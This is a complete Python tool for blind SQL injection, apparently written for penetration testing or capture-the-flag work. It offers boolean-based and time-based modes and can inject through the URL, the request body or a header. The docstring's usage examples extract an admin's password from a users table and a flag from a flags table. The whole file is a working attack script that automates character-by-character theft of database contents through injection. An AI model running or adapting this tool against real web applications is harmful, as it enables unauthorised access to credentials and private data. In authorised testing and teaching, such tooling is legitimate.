#!/usr/bin/env python3
"""Blind SQL injection extractor: boolean-based by default, --time for delays.

Put FUZZ where the injection goes (URL, --data body or a header), describe the
payload with {cond}, and say what to read with --expr.

  # boolean-blind: response differs between a true and a false condition
  python sqli_blind.py "http://t.tld/login" --data "username=FUZZ&password=x" \
      --payload "admin' AND ({cond})-- -" \
      --expr "SELECT password FROM users WHERE username='admin' LIMIT 1"

  # time-based: the page looks identical no matter what
  python sqli_blind.py "http://t.tld/item?id=FUZZ" --time --sleep 2 \
      --payload "1 AND ({cond})" --expr "SELECT flag FROM flags LIMIT 1"

  # header / cookie injection, SQLite function
  python sqli_blind.py "http://t.tld/" -H "Cookie: session=FUZZ" \
      --payload "' AND ({cond})-- -" --expr "SELECT sqlite_version()"

The condition is built as ASCII(SUBSTR((expr),i,1)) > n for a binary search,
then verified with =. {i} is the character position, {c} the compared value.
Use --substr SUBSTRING on SQL Server, --charset to narrow the alphabet.
"""
import argparse
import hashlib
import sys
import time
from urllib.parse import quote

import requests

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass


def parse_cookie(raw):
    jar = {}
    for part in (raw or "").split(";"):
        if "=" in part:
            key, value = part.split("=", 1)
            jar[key.strip()] = value.strip()
    return jar


def parse_headers(items):
    headers = {}
    for item in items or []:
        if ":" in item:
            key, value = item.split(":", 1)
            headers[key.strip()] = value.strip()
    return headers


def main():
    ap = argparse.ArgumentParser(description="Boolean/time blind SQLi extractor")
    ap.add_argument("url", help='target URL, put FUZZ where the payload goes')
    ap.add_argument("--payload", required=True,
                    help='injection template, must contain {cond}, e.g. "admin\' AND ({cond})-- -"')
    ap.add_argument("--expr", required=True,
                    help='SQL expression to read, e.g. "SELECT password FROM users LIMIT 1"')
    ap.add_argument("--substr", default="SUBSTR", help="SUBSTR (default), SUBSTRING for SQL Server")
    ap.add_argument("--data", help="request body, put FUZZ in it for POST")
    ap.add_argument("--method", help="default GET, or POST when --data is given")
    ap.add_argument("--cookie", help='"a=b; c=d"')
    ap.add_argument("-H", "--header", action="append", metavar="K: V",
                    help="extra header, FUZZ may appear in the value")
    ap.add_argument("--time", action="store_true", help="time-based mode (SLEEP)")
    ap.add_argument("--sleep", type=float, default=3.0, help="seconds for time mode (default 3)")
    ap.add_argument("--sleep-func", default="SLEEP({sleep})",
                    help='sleep expression, e.g. "pg_sleep({sleep})" (default SLEEP({sleep}))')
    ap.add_argument("--time-factor", type=float, default=0.6,
                    help="fraction of --sleep that counts as delayed (default 0.6)")
    ap.add_argument("--marker", help="text that only appears on a TRUE response")
    ap.add_argument("--charset", default="".join(chr(c) for c in range(32, 127)),
                    help="characters to expect in the output (default printable ASCII)")
    ap.add_argument("--start", type=int, default=1, help="first character position (default 1)")
    ap.add_argument("--max-len", type=int, default=128, help="max characters to read (default 128)")
    ap.add_argument("--no-length", action="store_true",
                    help="skip the LENGTH() check; stop when a position yields nothing")
    ap.add_argument("--encode", action="store_true",
                    help="percent-encode payloads in --data (URL is always encoded)")
    ap.add_argument("--no-encode", action="store_true",
                    help="do not percent-encode payloads placed in the URL")
    ap.add_argument("--timeout", type=float, default=15)
    ap.add_argument("--delay", type=float, default=0.0, help="seconds between requests")
    ap.add_argument("--retries", type=int, default=2)
    ap.add_argument("--allow-redirects", action="store_true")
    args = ap.parse_args()

    if "{cond}" not in args.payload:
        sys.exit("--payload must contain {cond}")
    if "{sleep}" not in args.sleep_func:
        sys.exit("--sleep-func must contain {sleep}")

    headers_base = parse_headers(args.header)
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (sqli-blind)"})
    if args.cookie:
        session.cookies.update(parse_cookie(args.cookie))

    method = args.method or ("POST" if args.data else "GET")
    stats = {"n": 0}

    def send(payload):
        url, data = args.url, args.data
        headers = dict(headers_base)
        encoded = quote(payload, safe="")
        if "FUZZ" in url:
            url = url.replace("FUZZ", payload if args.no_encode else encoded)
        elif data and "FUZZ" in data:
            data = data.replace("FUZZ", encoded if args.encode else payload)
        elif any("FUZZ" in value for value in headers.values()):
            headers = {key: value.replace("FUZZ", payload) for key, value in headers.items()}
        else:
            sys.exit("put FUZZ in the URL, --data or a header value")

        last_error = None
        for attempt in range(args.retries + 1):
            try:
                if args.delay:
                    time.sleep(args.delay)
                stats["n"] += 1
                return session.request(
                    method, url, data=data, headers=headers,
                    timeout=args.timeout, allow_redirects=args.allow_redirects,
                )
            except requests.RequestException as exc:
                last_error = exc
                time.sleep(0.5 * (attempt + 1))
        raise last_error

    def fingerprint(response, payload):
        body = response.content
        for token in {payload, quote(payload, safe=""), quote(payload)}:
            body = body.replace(token.encode(), b"")
        return response.status_code, len(body), hashlib.sha1(body).hexdigest()[:12]

    def timed(payload):
        start = time.perf_counter()
        response = send(payload)
        return response, time.perf_counter() - start

    def build(condition):
        return args.payload.replace("{cond}", condition)

    def wrapped(condition):
        if not args.time:
            return condition
        sleep_expr = args.sleep_func.replace("{sleep}", str(args.sleep))
        return f"CASE WHEN ({condition}) THEN {sleep_expr} ELSE 0 END"

    expr = args.expr
    substr = args.substr

    def cond_gt(value):
        return f"ASCII({substr}(({expr}),{{i}},1))>{value}"

    def cond_eq(value):
        return f"ASCII({substr}(({expr}),{{i}},1))={value}"

    # --- calibrate true / false ------------------------------------------------
    print(f"target: {method} {args.url}")
    print(f"payload: {args.payload}")
    print(f"expr:    {expr}\n")

    if args.time:
        false_resp, t_false = timed(build(wrapped("1=2")))
        true_resp, t_true = timed(build(wrapped("1=1")))
        threshold = t_false + args.sleep * args.time_factor
        print(f"time mode: false={t_false:.2f}s true={t_true:.2f}s "
              f"threshold={threshold:.2f}s (sleep={args.sleep}s)")
        if t_true < threshold:
            print("  !! true condition was not slower - check --sleep-func / --sleep / the payload")

        def is_true(condition):
            _, elapsed = timed(build(wrapped(condition)))
            return elapsed >= threshold
    else:
        true_resp = send(build("1=1"))
        false_resp = send(build("1=2"))
        true_fp = fingerprint(true_resp, build("1=1"))
        false_fp = fingerprint(false_resp, build("1=2"))
        print(f"true  fingerprint: {true_fp[0]} {true_fp[1]} bytes sha={true_fp[2]}")
        print(f"false fingerprint: {false_fp[0]} {false_fp[1]} bytes sha={false_fp[2]}")
        if args.marker:
            print(f"using marker: {args.marker!r}")
        elif true_fp == false_fp:
            sys.exit("true and false responses look identical - rerun with --time --sleep 3")

        def is_true(condition):
            response = send(build(condition))
            if args.marker:
                return args.marker in response.text
            return fingerprint(response, build(condition)) == true_fp

    # --- extract ---------------------------------------------------------------
    ords = sorted({ord(ch) for ch in args.charset})
    if not ords:
        sys.exit("--charset is empty")
    low, high = ords[0], ords[-1]
    extracted = []
    started = time.time()

    for position in range(args.start, args.start + args.max_len):
        if not args.no_length and not is_true(f"LENGTH(({expr}))>={position}"):
            break

        lo, hi = low, high
        while lo < hi:
            mid = (lo + hi) // 2
            if is_true(cond_gt(mid).format(i=position)):
                lo = mid + 1
            else:
                hi = mid
        candidate = lo

        if not is_true(cond_eq(candidate).format(i=position)):
            candidate = None
            for value in ords:
                if is_true(cond_eq(value).format(i=position)):
                    candidate = value
                    break
        if candidate is None:
            break

        char = chr(candidate)
        extracted.append(char)
        print(f"[{position:03d}] {char!r} (0x{candidate:02x})  requests={stats['n']}", flush=True)

    print("\n" + "-" * 60)
    result = "".join(extracted)
    print(f"result: {result!r}")
    print(f"requests: {stats['n']}   elapsed: {time.time() - started:.1f}s")
    print("\nIf nothing came out: check the true/false condition manually in Burp, try")
    print("--substr SUBSTRING, or quote --expr differently for your database.")


if __name__ == "__main__":
    main()
